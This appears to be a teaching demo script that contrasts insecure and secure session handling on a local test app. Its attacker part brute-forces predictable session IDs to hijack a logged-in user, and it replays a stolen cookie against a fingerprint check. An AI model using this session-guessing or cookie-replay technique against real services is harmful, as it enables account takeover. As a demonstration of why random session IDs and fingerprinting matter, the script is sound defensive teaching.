#!/usr/bin/env python3
import requests

BASE = "http://127.0.0.1:5026"

victim = requests.Session()
victim.post(f"{BASE}/insecure/login", data={"u": "alice", "p": "alice123"})
print("[victim] logged in to insecure app, cookie SID =", victim.cookies.get("SID"))

print("\n[attacker] guessing session IDs 1000-1010 ...")
for sid in range(1000, 1011):
    r = requests.get(f"{BASE}/insecure/profile", cookies={"SID": str(sid)})
    if "Welcome" in r.text:
        print(f"[attacker] HIJACKED session {sid}: {r.text.split('</h2>')[0].replace('<h2>', '')}")
        break

v2 = requests.Session()
v2.post(f"{BASE}/secure/login", data={"u": "bob", "p": "bob123"})
print("\n[victim] logged in to secure app, cookie SSID =", v2.cookies.get("SSID")[:12] + "...")
print("[attacker] 2^256 possible IDs - guessing is hopeless. Even with a stolen cookie and a different User-Agent:")
r = requests.get(f"{BASE}/secure/profile", cookies={"SSID": v2.cookies.get("SSID")}, headers={"User-Agent": "EvilBrowser"})
print("[server]", "Session fingerprint mismatch" in r.text and "session killed - hijack blocked" or r.text[:80])
